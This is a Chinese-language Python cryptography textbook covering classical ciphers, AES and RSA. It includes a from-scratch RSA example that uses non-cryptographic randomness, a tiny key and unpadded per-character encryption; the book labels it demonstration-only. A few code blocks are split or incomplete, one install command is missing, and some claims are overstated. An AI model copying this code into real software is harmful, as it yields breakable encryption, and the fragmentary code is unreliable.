

# Python 密码学


# 引言

欢迎来到《Python密码学》。在本书中，我们将踏上一段探索迷人密码学世界的旅程，在这里，保护信息的艺术与Python编程的力量相遇。

几个世纪以来，密码学在保护敏感数据方面发挥了不可或缺的作用。在当今的数字时代，其重要性比以往任何时候都更加显著，因为我们依赖于安全的通信、数据保护和隐私。Python以其简洁性和多功能性，成为探索密码学概念和实现强大加密解密技术的理想伙伴。

本书旨在为您提供对密码学及其在Python中实际应用的全面理解。无论您是希望掌握基础知识的初学者，还是渴望提升技能的经验丰富的程序员，您都会在本书中找到宝贵的见解和实践项目。

我们的旅程将涵盖对称和非对称密码学的基础知识、密码学库和工具、安全通信以及允许您应用所学知识的实际项目。

当我们深入探索Python密码学领域时，我们强调负责任和合乎道德地使用这些强大的工具，并强烈反对任何滥用或恶意意图。我们的目标是赋予您知识，使您能够保护敏感数据、确保隐私并构建安全的应用程序。

在本书中，您会在叙述中遇到“我”和“我们”。这种变化源于我们的工作流程：单个作者添加代码片段，然后由其他作者进行审阅。“我”表示由一位作者贡献的部分，而“我们”则指我们的集体见解。尽管我们进行了严格的审阅工作，但如果您发现任何错误，请通过[电子邮件](mailto:email@example.com)或[联系表单](http://example.com/contact)与我们联系。

那么，让我们开始探索Python密码学，揭开这个迷人领域的奥秘。

# 关于作者

## Muhammad Abdullahi

小时候，我总是对电影中的黑客着迷。我想知道黑客是如何从完全不同的位置访问人们的设备的。如果你看过《黑客军团》或任何黑客电影，你就会明白我在说什么。这激发了我对道德黑客和网络安全（总体上）的兴趣，以满足我的好奇心。我想这永远不会结束！

我叫Muhammad，是一名认证的网络安全分析师和计算机程序员。密码学一直是我心中一个特别的领域。代码、密码和安全通信的世界一直让我着迷。从一开始，我就被密码学技术如何保护敏感信息和确保隐私的想法所吸引。

通过这些文字，我的目标是分享这个迷人的密码学和网络安全世界的秘密。无论您是这个领域的新手还是经验丰富的程序员，本书都提供了一段全面的旅程，将满足您的好奇心并为您配备抵御数字威胁的技能。

如果您有任何疑问，请随时[在此](http://example.com/contact)联系我。

## 阿卜杜勒阿迪姆·法赫利

我是一名自学成才的Python程序员，热衷于构建自动化脚本和道德黑客工具，因为我对网络安全、网络爬虫以及任何涉及数据的事物都充满热情。我创建了[The Python Code](https://thepythoncode.com)网站，旨在分享我在Python学习中发现的有趣内容的微薄知识和进展。

我的名字是[阿卜杜勒阿迪姆·法赫利](https://thepythoncode.com)。阿卜杜（Abdou）是阿卜杜勒阿迪姆（Abdeladim）的简称；所以你可以叫我阿卜杜！

我编程已有六年多，学习了Python，我想我会永远沉浸其中。我们编写这本书是为了分享我们所知的关于Python与密码学协同作用的知识。

如果您有任何疑问，请随时[在此联系我](https://thepythoncode.com/contact)。

## 免责声明

本书《Python密码学》中提供的信息仅供教育目的。我们已尽勤勉之责确保内容的准确性和可靠性。需要特别指出的是，本书讨论的技术和示例旨在增强您对密码学和Python编程的理解，而非鼓励或认可任何非法或恶意活动。

作者强烈反对任何对所提供知识的误用。也建议读者在应用本书讨论的概念时保持谨慎并自行判断。

对于因误用、误解或应用本书所含信息而导致的任何行为或后果，作者概不负责。此外，在使用密码学技术和Python编程进行任何目的时，遵守当地法律、法规和道德标准至关重要。

读者需对自己的行为和决定负责。通过阅读本书，您即承认作者不对因所提供信息而产生的任何直接或间接损害、损失或责任负责。

请始终优先考虑负责任且合乎道德地使用密码学知识和Python编程技能。

## 目标读者

本书面向希望学习密码学的信息安全爱好者，以及希望构建酷炫项目的Python程序员（初学者和专家）。但是，如果您不具备Python编程语言知识，我们强烈建议您快速学习一门入门课程。您可以通过免费的YouTube入门课程快速了解Python基础，例如[FreeCodeCamp的Python入门](https://www.youtube.com/watch?v=rfscVS0vtbw)。如果您更喜欢阅读（基于文本的教程），可以通过[W3Schools](https://www.w3schools.com/python/)学习基础知识。

如果您已经了解Python，并且熟悉变量、数据类型、条件、循环和函数等概念，那么您就可以开始了！

## 要求

阅读本书的基本要求是您的热情、Python编程基础知识、一台计算机、互联网连接以及一杯咖啡！

另外，请注意，我们将在本书中构建的程序将使用Python 3编写。因此，请确保您的计算机上安装了Python 3.6+，因为本书将大量使用F字符串（因为它们非常方便），而F字符串是在Python 3.6中引入的。同时，请确保Python 3.6已添加到您的系统PATH中，无论您运行的是什么操作系统。

## 本书使用的工具

尽管您在购买电子书时可能已经下载了程序，但您仍然可以在[此GitHub仓库](https://github.com)中找到它们。尽管我们分享这些程序是为了让事情变得更容易，但最好先学习本书中的思想，然后跟着编写代码。我们即将编写的程序背后有很多理论。仅仅复制粘贴对您帮助不大。

此外，代码片段被设计为独立的脚本，以便读者可以轻松地深入任何部分并运行程序。因此，请理解重复说明或解释的必要性。

## 关键概念

在阅读本书的过程中，您将遇到以下术语：

- **密码：** 一套系统化、结构化的规则或程序，旨在将普通且可理解的消息（称为明文）转换为编码或秘密消息（称为密文）。密码在保护信息方面起着至关重要的作用，它使得未经授权的人员难以解读原始消息。解密是加密的反过程。
- **密码分析：** 在未经授权的情况下，研究和实践解密和理解秘密代码及加密信息的学科。它涉及全面检查密码系统以揭示弱点，从而实现对隐藏内容的未授权访问。
- **明文：** 未经修改的、原始的可读且可理解的消息形式。这是通信过程在进行加密以保护其内容之前的起点。
- **密文：** 对明文应用密码或加密算法的结果，产生一个隐藏的、通常复杂的消息，旨在没有正确的解密方法或密钥的情况下无法读取。
- **加密：** 通过应用特定算法（通常还有密钥）将明文消息转换为密文的系统过程。加密是在传输或存储过程中保护信息的基本技术，确保其机密性。
- **解密：** 加密的逆过程，解密涉及使用特定的解密算法（以及相应的密钥，如果适用）将密文转换回其原始的明文形式。此过程对于授权方访问和理解隐藏信息至关重要。

# 第一章：密码学导论

### 1.1 什么是密码学？

密码学是一门通过数学技术和算法来保护信息的复杂科学与艺术。其核心在于将可读数据（称为明文）转换为称为密文的不可理解格式。这种转换是通过应用密码算法（本质上是一套规则和程序）来实现的。

许多人不知道或未能意识到的一个事实是，尽管密码学常与现代网络安全联系在一起，但它远非近期的发展。密码学是一门古老的学科，拥有丰富的历史，远远超出了数字时代。

密码学的主要目标是确保只有授权的个人或系统才能理解原始信息。为此，使用了密码密钥——一个与算法结合使用的秘密值，用于加密和解密数据。密码学的力量在于这些算法的复杂性、底层数学问题的计算难度以及密钥的安全管理。

历史上，密码学在战争和冲突期间保护敏感信息方面发挥了至关重要的作用。一个著名的例子是恩尼格玛机。它在第二次世界大战期间被德国人使用，采用复杂的转子和设置系统来加密信息。盟军在布莱切利公园的英国密码分析师领导下，为解密恩尼格玛加密信息所做的努力，通过提供宝贵的情报，在战争中发挥了关键作用。

另一个重要但古老得多的密码学方法是凯撒密码。以尤利乌斯·凯撒命名，他使用它来保护自己的通信，凯撒密码是一种替换密码，其中明文中的每个字母在字母表中向下移动一定数量的位置。例如，如果移动1位，'A'将被替换为'B'，'B'被替换为'C'，依此类推。尽管与恩尼格玛机相比很简单，但凯撒密码标志着密码学早期的一个关键步骤。

如今，它已成为我们数字基础设施不可或缺的一部分，保护着互联网上的通信、金融交易以及个人数据的机密性。

密码学不仅仅是保密的工具；它是互联世界中信任与安全的基石，理解其原理对于任何涉足信息安全和隐私领域的人来说都是基础。

### 1.2 密码学的重要性

密码学根植于历史，已演变为我们现代数字社会的基本要素，在我们的数字生活中扮演着至关重要的角色。其重要性可以通过历史事件和当代应用来理解：

- **从古代文明到现代：** 密码学的历史之旅始于古代文明使用原始方法编码敏感信息。从古罗马的凯撒密码到文艺复兴时期及以后，密码学为安全通信奠定了基础。
- **数字时代的安全通信：** 在当今互联的世界中，密码学是安全通信的基石。它确保了通过互联网交换的信息的机密性和完整性，促进了在线互动、金融交易和个人通信的信任。

## 1.3 密码学的类型

既然我们对密码学有了大致的了解，我们认为现在是讨论密码学各种类型的合适时机。它们包括：

1.  **对称密码学**：一种使用单一共享密钥来加密和解密信息的方法。在这种方法中，相同的密钥既用于将明文（原始消息）加密为密文（加密消息），也用于随后将密文解密回明文。这个共享密钥的安全交换和保护对于维护通信的机密性和完整性至关重要。对称密码学以其简单性和高效性而闻名，使其适用于快速且实用的数据安全应用。

2.  **非对称密码学**，也称为公钥密码学，是一种使用一对数学上相关的密钥——公钥和私钥——来加密和解密信息的方法。这些密钥作为互补对发挥作用，信息仅使用其中一个密钥加密，但可以使用另一个密钥解密。公钥可以自由共享，而非对称密码学提供了一个额外的安全层，并在无需双方共享共同密钥的情况下促进安全通信。这种方法通常用于安全数据传输、数字签名和密钥交换协议等任务。

3.  **密码学哈希函数**：是将输入数据转换为固定大小字符字符串（称为哈希值）的数学算法。这些函数被设计为单向的，这意味着从哈希值反向推导出原始输入在计算上是不可行的。哈希函数对于确保数据完整性、为输入数据创建唯一指纹以及为密码存储和数字签名提供安全机制至关重要。

在未来的章节中，我们将非常详细地讨论每一个类型，甚至会看到如何在 Python 中实现它们。现在，去倒杯咖啡（如果你还没有的话），然后继续看下去吧！

# 第二章：对称密码学

### 2.1 对称密码学简介

正如我们在前一章简要讨论的那样，对称密码学，也称为密钥密码学，使用单一密钥进行加密和解密。该密钥在发送方和接收方之间共享，并对其他任何人保密。这个共享密钥对于信息的安全传输至关重要。

让我们用著名的 Alice、Bob 和 Trudy 角色来解释对称密码学：

假设 Alice 想给 Bob 发送一条消息。一条 Alice 认为非常机密的消息。因为它是机密的，她不希望像 Trudy 这样的窥探猫能够访问该消息。使用对称密码学，她会用一个密钥加密她的消息。这个密钥已经安全地与 Bob 共享，然后 Bob 将使用它来解密并阅读消息。这基本上就是它的工作原理。抱歉，Trudy！

让我们更详细地探讨对称密码学。

### 加密过程

1.  **明文到密文**：对称密码学始于明文，即需要安全发送的原始消息。这个明文使用加密算法转换为密文。该算法，例如 [DES（数据加密标准）](https://en.wikipedia.org/wiki/Data_Encryption_Standard)、[AES（高级加密标准）](https://en.wikipedia.org/wiki/Advanced_Encryption_Standard) 或 [Blowfish](https://en.wikipedia.org/wiki/Blowfish_(cipher))，基于共享密钥对明文进行操作。
2.  **共享密钥的使用**：共享密钥决定了加密算法将如何把明文转换为密文。密钥作为算法的参数，使其能够对数据执行特定的转换。
3.  **生成的密文**：此加密过程的输出是密文。这个加密消息在没有密钥的情况下是不可读的，表现为一串混乱或随机的字符序列。

### 解密过程

1.  **接收密文**：当收到加密消息时，接收方使用相同的加密算法和共享密钥将密文解密回明文。
2.  **解密算法**：解密过程涉及应用解密算法，这是加密算法的逆操作。使用相同的共享密钥将密文转换回原始明文。
3.  **恢复原始明文**：解密完成后，原始消息被检索出来，与加密前的初始明文相同。

#### 密钥管理

-   **密钥分发**：在发送方和接收方之间安全地共享密钥而不被拦截，是对称密码学中的一个主要挑战。密钥交换协议或安全密钥存储等技术至关重要。
-   **密钥安全**：共享密钥的机密性和完整性至关重要。密钥机密性的任何泄露都可能导致安全漏洞。

#### 对称密码学的优势与局限性

#### 优势

-   **速度和效率**：对称加密和解密过程通常比非对称密码学更快，需要的计算资源更少，使其非常适合处理大量数据。

### 2.2 替换密码

替换密码是一种加密方法，其中消息中的每个明文字母都根据一个固定系统被替换为不同的字母。它涉及根据一个规则系统将明文单元替换为密文。最简单和最早的加密技术之一，[凯撒密码](https://en.wikipedia.org/wiki/Caesar_cipher)（由[尤利乌斯·凯撒](https://en.wikipedia.org/wiki/Julius_Caesar)使用），就是替换密码的一个例子。

凯撒密码（移位密码）是最基本的替换密码；它涉及将字母表按固定位置数进行移位。例如，移位3会将A替换为D，B替换为E，等等。凯撒密码的一个特例是[ROT13](https://en.wikipedia.org/wiki/ROT13)，其中移位是13个位置，因此A被替换为N，B被替换为O，等等。正如你可能从目录中看到的，我们将在第6章中了解如何用Python实现这一点。

### 加密过程

1.  **字母移位**：在凯撒密码中，明文中的每个字母在字母表中向下或向上移动一定数量的位置。例如，使用移位3，字母'A'会变成'D'，'B'变成'E'，依此类推。
2.  **密钥使用**：这里的“密钥”是在字母表中移位的位置数。发送方和接收方必须就这个“密钥”达成一致，以确保正确解密。
3.  **生成密文**：通过将每个字母替换为按约定位置数移位后的字母，原始消息被转换为密文。

### 解密过程

1.  **反向移位**：要解密消息，接收方使用约定的密钥将密文中的每个字母移回其原始位置。例如，如果加密使用的密钥是3，解密将把密文中的每个字母向后移动三个位置。
2.  **恢复明文**：解密的结果提供了从接收到的密文中恢复的原始消息。

#### 优点和局限性

##### 优点

-   **实现简单**：替换密码易于实现和理解，使其适用于教育目的或基本加密需求。

#### 局限性

-   **易受攻击**：它们很容易通过[频率分析](https://en.wikipedia.org/wiki/Frequency_analysis)破解，其中语言中字母的频率有助于解密加密消息。
-   **安全弱点**：安全性在很大程度上依赖于密钥的复杂性。在密钥集有限的情况下（例如凯撒密码的26个密钥），加密很容易被破解。

### 2.3 置换密码

置换密码是一种密码学方法，它涉及重新排列明文中字符的顺序以创建密文，而不改变实际字符。与替换密码不同，置换密码不改变字符本身，而是改变它们在消息中的位置。

#### 置换密码的类型

1.  **列置换**：涉及将明文按行书写，然后根据定义的密钥重新排列行的列。
2.  **栅栏密码**：明文以锯齿形图案书写，然后读出以创建密文。

### 加密过程

1.  **重新排列字符**：与替换密码中的字符替换不同，置换密码重新排列明文消息中字符的顺序。
2.  **使用密钥**：一个“密钥”决定了重新排列字符的模式或方法。发送方和接收方都必须知道这个密钥才能成功解密。
3.  **生成密文**：重新排列后的字符成为密文，保留原始字符但改变其顺序。

### 解密过程

1.  **反向重排**：要解密消息，接收方使用已知的密钥将密文中的字符重新排列回其原始顺序。
2.  **恢复明文**：密文中重新排列的字符被重新排序以揭示原始明文消息。

#### 优点和局限性

##### 优点

-   **通过重排提供安全性**：置换密码通过改变明文中字符的位置来提供安全性，使得在没有密钥的情况下更难解密。

#### 局限性

-   **频率分析漏洞**：尽管重新排列了字符，但置换密码容易受到频率分析和其他解密技术的影响，尤其是在较短的消息中。
-   **密钥依赖性**：安全性在很大程度上依赖于密钥的保密性和复杂性，如果密钥泄露，解密会变得更容易。

### 2.4 高级加密标准（AES）

#### 简介

高级加密标准（AES）是对称密码学领域的一个关键算法。AES于2001年被美国国家标准与技术研究院（NIST）正式采纳，已成为全球保护数字信息的事实标准。它通过严格的评估过程被选中，以取代过时的数据加密标准（DES），主要是因为它在抵御攻击方面的优越强度和在各种应用中的效率。

#### AES的工作原理

AES的独特之处在于其使用128位的固定块大小，并支持128、192或256位的密钥长度。AES加密机制的核心是在多轮中执行的一系列操作，轮数由密钥长度决定：128位密钥为10轮，192位密钥为12轮，256位密钥为14轮。

加密过程每轮涉及四个主要步骤：

-   **字节替换**：一个非线性替换步骤，其中每个字节根据查找表被替换为另一个字节。
-   **行移位**：一个置换步骤，其中每个状态行被循环移位若干次。
-   **列混合**：一个混合操作，作用于状态的列，组合每列中的四个字节。
-   **轮密钥加**：当前块与扩展密钥的一部分进行简单的按位异或。

这些操作共同确保了高度的混淆和扩散，这是密码学的基本原理，对于AES抵御密码攻击的稳健性至关重要。

#### AES的主要特点

-   **强大的安全性**：AES的结构使其能够抵抗已知攻击，包括所有暴力破解尝试，这使其适合保护高度敏感的信息。
-   **跨平台效率**：AES被设计为在软件和硬件中都高效，适用于从高端服务器到低资源设备的各种平台。
-   **灵活性和多功能性**：凭借对多种密钥长度的支持，AES可以适应几乎任何应用的安全性和性能需求。

#### AES在现代密码学中的意义

AES被采纳为标准反映了其在保护电子数据方面的重要性。它广泛应用于各种应用，从加密文件和数据库到保护无线通信和金融交易。AES的可靠性和性能也使其成为全球政府和军事加密系统的首选。

AES的引入标志着密码学领域的一个重要里程碑。其安全、高效和灵活的设计使AES成为抵御网络威胁的武器库中不可或缺的工具。理解AES的基础知识和应用对于开发人员、程序员和网络安全专业人员都至关重要，确保在日益互联的世界中数字信息的机密性和完整性。

### 2.5 在Python中实现对称密码学

现在我们已经理解了对称密码学背后的概念，在本节中，我们将了解如何在Python中实现对称密码学。

请理解，这些解释经过简化，以阐明Python中对称密码学的基本概念。对于编码爱好者，接下来将有一个详细的编码章节。请耐心等待，我们首先建立坚实的基础。更多编码内容即将推出。

### 入门

对称密码学可以使用提供各种加密算法的库在Python中实现。`cryptography`库是一个流行的Python库，提供实现对称加密的功能。

你可以通过运行以下命令安装它：

### 2.6 本章小结

在本章中，我们探索了对称密码学的基础领域，揭示了保障我们数字对话安全的原理。从替换和置换密码等基础但有效的技术，到强大的高级加密标准（AES），我们看到了这些方法对于保护信息的重要性。

对称密码学兼具效率与安全性，使其在我们的数字世界中不可或缺。通过我们的探索，包括动手实践的Python实现，我们获得了知识，并对加密的艺术与科学有了更深的体会。

展望未来，让我们将本章作为坚实的基础，提醒我们安全密钥管理的重要性以及加密在保护隐私方面的力量。探索更广阔的密码学宇宙之旅才刚刚开始，我们在此讨论的原理将在我们深入更复杂领域时起到关键作用。

# 第三章：非对称密码学

## 3.1 非对称密码学简介

在本章中，我们将讨论非对称密码学。与对称密码学不同，非对称密码学，也称为公钥密码学，使用一对不同的密钥——一个公钥和一个私钥——其中用一个密钥加密的信息只能用这对密钥中的另一个密钥解密。这种革命性的方法解决了对称密码学的密钥分发挑战，提供了更高的安全性。

人物回顾：爱丽丝、鲍勃和特鲁迪

假设爱丽丝打算向鲍勃发送一条机密信息。在非对称密码学中，爱丽丝使用鲍勃公开可用的公钥加密信息，确保只有拥有相应私钥的鲍勃才能解密并访问该信息。尽管特鲁迪可以访问公钥，但没有私钥她无法解密信息。特鲁迪真是不幸，不是吗？坚强点，特鲁迪！

既然我们了解了非对称加密背后的基本思想，让我们更深入地探讨加密过程。

### 加密过程

1.  **公钥和私钥**：鲍勃生成一对密钥：一个公钥，他公开分享；一个私钥，他保密保存。
2.  **使用公钥加密**：爱丽丝获取鲍勃的公钥并加密她的信息。此密文只能使用鲍勃的私钥解密。
3.  **安全传输**：爱丽丝将加密后的信息发送给鲍勃，知道只有他，凭借其私钥，才能访问原始明文。

### 解密过程

1.  **私钥解密**：预定的接收者鲍勃使用他的私钥解密用其公钥加密的信息，揭示原始明文。
2.  **机密通信**：私钥的使用确保只有鲍勃可以访问爱丽丝发送的机密信息。

### 密钥管理与安全

-   **公钥分发**：鲍勃自由分享他的公钥用于加密，使其对任何希望向他发送加密信息的人可用。
-   **私钥保护**：保护私钥至关重要。只有预定的接收者鲍勃拥有解密发送给他的信息的私钥。

### 非对称密码学的优势与局限性

#### 优势

-   **增强的安全性**：非对称密码学消除了共享密钥的需要，显著提高了通信的安全性。这种方法降低了密钥被拦截和滥用的风险。
-   **简化密钥分发**：公钥可以广泛共享，与对称密码学相比，简化了密钥分发过程。这促进了在开放网络上更轻松、更安全的通信。
-   **不可否认性和身份验证**：非对称密码学提供不可否认性和身份验证，确保发送者

#### 局限性

- **性能**：非对称加密通常比对称加密更慢且计算强度更高，因此不太适合处理大量数据。
- **密钥管理复杂性**：管理和保护私钥，确保其安全且未被泄露，是非对称加密学中的一个重大挑战。
- **可扩展性问题**：管理大量密钥可能成为问题，尤其是在用户数量增加时。这种可扩展性问题在大型系统中可能变得繁琐且资源密集。
- **公钥交换时易受中间人攻击**：虽然私钥保持安全，但非对称加密在交换公钥时可能容易受到中间人攻击。攻击者可以拦截公钥并用自己的公钥替换，如果公钥未得到适当认证，就可能解密和篡改消息。这凸显了安全且经过验证的公钥交换机制在防止此类攻击中的重要性。

## 3.2 公钥与私钥

正如我们之前所确立的，非对称加密依赖于一对公钥和私钥。这些密钥是通往王国的钥匙。让我们来谈谈它们。

### 公钥

- **可访问性：** 公钥对任何希望向其所有者发送加密消息的人开放。
- **加密：** 使用公钥加密的消息只能使用相应的私钥解密。

### 私钥

- **保密性：** 私钥被保密保存，仅密钥所有者知晓，用于解密使用其对应公钥加密的消息。
- **解密：** 任何使用公钥加密的消息只能由相应的私钥解密。

### 安全措施

1. **密钥长度与强度：** 更长的密钥长度通过使攻击者解密消息的难度呈指数级增长来显著增强安全性，因为破解它需要相当多的计算能力。
2. **密钥保护：** 私钥必须得到安全保护，防止未经授权的访问。其泄露可能导致所有加密数据的泄露。
3. **密钥过期与更新：** 密钥对应有明确的过期时间，需要定期更新以降低与长期暴露和潜在漏洞相关的风险。
4. **密钥对创建与管理：** 这些密钥对的生成和管理至关重要。它们需要仔细的流程以确保其有效性和安全性。有效的密钥对管理还包括吊销流程，允许在密钥泄露或不再需要时宣布其无效。

### 核心原则

1. **密钥生成：** 密钥对是通过数学方式生成的，因此两个密钥相互关联，并能解密彼此的消息。
2. **仅加密与仅解密：** 公钥用于加密，而私钥用于解密。任何一个密钥都不能同时执行这两种功能。
3. **安全信息交换：** 这些密钥的配对允许在不交换密钥的情况下进行安全通信，从而增强数据的机密性。

## 3.3 应用

1. **数字签名：** 私钥用于创建数字签名，确保数据的真实性和完整性，而相应的公钥用于验证签名。
2. **安全通信：** 非对称加密在PGP和GPG等协议中用于加密电子邮件和消息，增强了数字通信中的隐私和安全性。
3. **用于安全网站的SSL/TLS：** 非对称加密是SSL/TLS协议的基础，该协议在网页浏览器和服务器之间建立安全连接，以网址中的‘HTTPS’为标志。
4. **密钥交换机制：** 它也用于密钥交换机制，例如Diffie-Hellman协议，使得在公共网络上安全共享密钥成为可能。

## 3.4 RSA加密与解密

RSA（Rivest-Shamir-Adleman）算法在非对称加密中脱颖而出。它基于素数的数学特性及其因式分解的困难性运作，确保安全的通信和数据完整性。“RSA”这个名字来源于其发明者的姓氏：Ron **R**ivest、Adi **S**hamir和Leonard **A**dleman。

### 密钥生成

该过程始于生成两个密钥：公钥和私钥，它们通过涉及大素数的数学原理紧密关联。

1. **密钥对创建：**
    - **选择素数：** 首先，选择两个大素数（*p* 和 *q*）。它们的位数很大，通常包含数百位数字。
    - **计算模数：** 通过将两个素数相乘（*n = pq*）得到模数（*n*）。这个模数同时出现在公钥和私钥中，其位长度代表了密钥长度。
    - **计算欧拉函数（φ）：** 另一个关键步骤是计算一个称为欧拉函数的值。这是通过将每个素数减一后相乘（φ(*n*) = (*p*-1)(*q*-1)）来完成的，它在制定密钥时起着至关重要的作用。
2. **公钥：**
    - 公钥由公钥指数 *e* 和模数 *n* 组成，被广泛分发并用于加密消息。
    - 指数 *e* 是一个小的奇数，通常是65537，并且与欧拉函数（φ）没有公因数。
3. **私钥：**
    - 私钥由相同的模数 $n$ 和一个私钥指数组成，记为 $d$。指数 $d$ 被计算为 $e$ 模 $\phi(n)$ 的模乘法逆元。简单来说，$d$ 是这样一个数：当它乘以 $e$ 并除以 $\phi(n)$ 时，余数为1。$d$ 和 $e$ 之间的这种特定关系使得RSA加密能够安全地工作，确保私钥可以解密公钥加密的内容。

### 加密与解密过程

1. **使用公钥加密：**
    - 任何人都可以使用接收者的公钥来加密消息。发送者执行模幂运算来加密数据。
    - 用数学术语表示，消息 $M$ 通过将其提升到公钥指数 $e$ 的幂，然后除以模数 $n$ 取余数来加密，表示为：
    $$C = M^e \mod n.$$
    其中 $C$ 是加密后的消息。

2. **使用私钥解密：**
    - 接收者使用其私钥解密使用其公钥加密的消息。同样，使用模幂运算将密文解密回原始明文。
    - 更详细地说，加密消息 $C$ 通过将其提升到私钥指数 $d$ 的幂，然后除以 $n$ 取余数来解密，表示为：
    $$M = C^d \mod n.$$
    其中 $M$ 是原始消息。

### 数学基础

1. **数学运算：** RSA依赖于对大素数进行因式分解的困难性，使得从公钥推导出私钥在计算上不可行。
2. **安全强度**：RSA的安全性在很大程度上取决于密钥长度；更长的密钥长度通过使攻击者更难破解加密来显著增强安全性。

RSA加密和解密，依赖于素数的数学特性，是现代安全通信的基本构建块，提供了强大的数据机密性和完整性。在下一小节中，我们将深入探讨如何用Python从零开始实现RSA。

### 在Python中从零开始实现RSA

在本节中，我们将使用Python执行RSA加密和解密，不使用任何加密库，以确保我们理解其概念。

#### 生成素数

我们从生成大素数开始，这对RSA算法至关重要。在开始编写代码之前，让我们先安装我们将用于一些辅助函数的sympy库：

```
$ pip install sympy
```

打开一个新的Python文件，将其命名为rsa_from_scratch.py，并跟随操作：

```python
import random
from sympy import isprime, mod_inverse

def generate_prime_candidate(length):
    """生成一个指定位长的随机奇整数。

    Args:
        length: 素数候选的位长。

    Returns:
        一个具有指定位长的随机奇整数。"""
```

#### 生成密钥对

RSA 密钥生成涉及创建两个大素数，并使用它们来生成公钥和私钥，正如前面所讨论的。`generate_keypair()` 函数执行此操作：

```python
def generate_keypair(keysize):
    """Generate a public and private key pair for RSA encryption.

    Args:
        keysize: The bit length of the keys to generate.

    Returns:
        A tuple containing the public key and private key pairs."""
    # Generate two large prime numbers
    p = generate_large_prime(keysize)
    q = generate_large_prime(keysize)
    # Calculate the modulus for the public and private keys
    n = p * q
    # Calculate Euler's totient function (phi)
    phi = (p-1) * (q-1)
    # Choose a public exponent
    e = 65537
    # Calculate the private exponent
    d = mod_inverse(e, phi)
    # Return the public and private key pairs
    return ((e, n), (d, n))
```

`generate_large_prime()` 函数使用 `generate_prime_candidate()` 函数生成一个随机奇数，然后检查它是否是素数。

我们使用 `sympy` 中的 `isprime()` 函数来检查一个数是否是素数。我们本可以自己实现一个，但 `sympy` 中的这个函数无疑比我们自己的更高效。

```python
def generate_large_prime(length):
    """Generate a large prime number of a specified bit length.

    Args:
        length: The bit length of the prime number to generate.

    Returns:
        A prime number with the specified bit length."""
    p = 4
    # Keep generating prime candidates until a prime number is found
    while not isprime(p):
        p = generate_prime_candidate(length)
    return p
```

```python
# Generate a random number of the specified length
p = random.getrandbits(length)
# Ensure the number is odd and has the highest bit set (to maintain length)
p |= (1 << length - 1) | 1
return p
```

#### 加密与解密

加密使用公钥执行，而解密使用私钥。两个操作都涉及模幂运算：

```python
def encrypt(pk, plaintext):
    """Encrypts a string (plaintext) using the public key (pk).

    Args:
        pk: A tuple containing the public key and modulus (e, n).
        plaintext: A string representing the message to be encrypted.

    Returns:
        A list of integers representing the encrypted message."""
    key, n = pk
    # Convert each letter in the plaintext to numbers based on the
    # character using more efficient modular exponentiation
    cipher = [pow(ord(char), key, n) for char in plaintext]
    return cipher
```

```python
def decrypt(pk, ciphertext):
    """Decrypts a list of integers (ciphertext) using the private key (pk).

    Args:
        pk: A tuple containing the private key and modulus (d, n).
        ciphertext: A list of integers representing the encrypted message.

    Returns:
        A string representing the decrypted message."""
    key, n = pk
    # Decrypt each number in the ciphertext and convert back to characters
    plain = [chr(pow(char, key, n)) for char in ciphertext]
    return ''.join(plain)
```

### 运行代码

现在，让我们使用一个小的密钥大小来模拟整个过程，以简化说明：

```python
if __name__ == '__main__':
    # Key size should be large (e.g., 2048 bits) for real applications
    keysize = 64  # Smaller size used here for simplicity
    print("Generating key pair...")
    public, private = generate_keypair(keysize)
    print("Public key:", public)
    print("Private key:", private)

    message = "Hello, RSA!"
    print("Original message:", message)
    encrypted_msg = encrypt(public, message)
    print("Encrypted message:", ''.join(map(lambda x: str(x), encrypted_msg)))
    decrypted_msg = decrypt(private, encrypted_msg)
    print("Decrypted message:", decrypted_msg)
```

因此，首先我们生成密钥对（公钥和私钥）。然后，在加密过程中，消息被转换为数字（基于 ASCII 值），并使用公钥进行加密。每个字符的 ASCII 值被提升到 $e$ 次幂，然后对 $n$ 取模。

加密后的消息，现在是一系列数字，使用私钥进行解密。每个数字被提升到 $d$ 次幂并对 $n$ 取模，将其转换回原始的 ASCII 值，然后转换为字符以形成原始消息。

以下是运行代码后的输出：

```
$ python rsa_from_scratch.py
Generating key pair...
Public key: (65537, 184006636690251934464700391783536704271)
Private key: (63927966046665948932444571887778480417, 184006636690251934464700391783536704271)
Original message: Hello, RSA!
Encrypted message:
1122302088685289758542831479135518887732827327615926006940454860632952841735011936188141613925961256258438951115991311936188141613925961256258438951159913270255603004177440846178621543598269681341565871405948448470316733109660719326563695979907071280285384722472898301819169646523989718289634441632844472102106179397439257042412458569357839670321112174176811821794288535219757888458481170346398912444141854115837084202353665
Decrypted message: Hello, RSA!
```

#### 重要说明

- **密钥大小：** 对于实际应用，出于安全考虑，建议密钥大小至少为 2048 位。在本示例中，我们使用了较小的密钥大小（您可以根据需要增加）用于演示目的。
- **效率：** 此实现未针对效率进行优化。应使用 `pycryptodome` 或 `cryptography`（我们将在本章后面看到）等库来实现更高效和安全的实现。
- **安全性：** 虽然本节提供了 RSA 的基本实现，但实际场景需要更健壮的实现和考虑，例如填充方案以防止各种密码学攻击。

### 结论

在本节中，我们逐步介绍了在 Python 中实现 RSA 加密算法的基本过程。这些基础知识可以作为更高级密码学实践的基础，并理解数字世界中如何实现安全通信。在下一节中，我们将使用 `cryptography` 库来更可靠地使用 RSA。

## 3.5 在 Python 中执行非对称加密

在本节中，我们将了解如何在 Python 中实现非对称加密。更具体地说，我们将生成 RSA 公钥和私钥，并使用它们来加密和解密文本消息。让我们开始吧。

### 入门

您不需要安装任何库，因为我们已经安装了 `cryptography`。如果还没有安装，请现在安装：

```
$ pip install cryptography colorama
```

我们还安装了 `colorama` 以获得彩色输出。打开一个 Python 文件，给它一个有意义的名称，如 `asymmetric_cryptography.py`，并跟着操作。

我们首先导入必要的库：

```python
from cryptography.hazmat.primitives.asymmetric import rsa  # Importing RSA key generation functionality.
from cryptography.hazmat.primitives.asymmetric import padding  # Importing padding for encryption and decryption.
from cryptography.hazmat.primitives import hashes  # Importing hashing algorithms for encryption.
from colorama import init, Fore  # Importing color formatting for terminal output.

init()  # Initialize colorama for colored terminal output.
```

### 生成密钥

然后，我们生成一个私钥。从生成的私钥中，我们派生出一个公钥：

```python
# Generate Key Pair.
private_key = rsa.generate_private_key(
    public_exponent=65537,  # Commonly used public exponent
    key_size=2048  # Size of the key in bits
)

public_key = private_key.public_key()  # Obtaining the corresponding public key.
```

因此，私钥是使用 RSA 生成的，密钥大小为 2048 位，公共指数为常用的 65537。公钥是从私钥派生出来的。

### 执行加密和解密

之后，我们使用接收者的公钥加密消息：

```python
# Message to be Encrypted.
text_to_encrypt = b"Cryptography with Python"  # Original message to be encrypted.
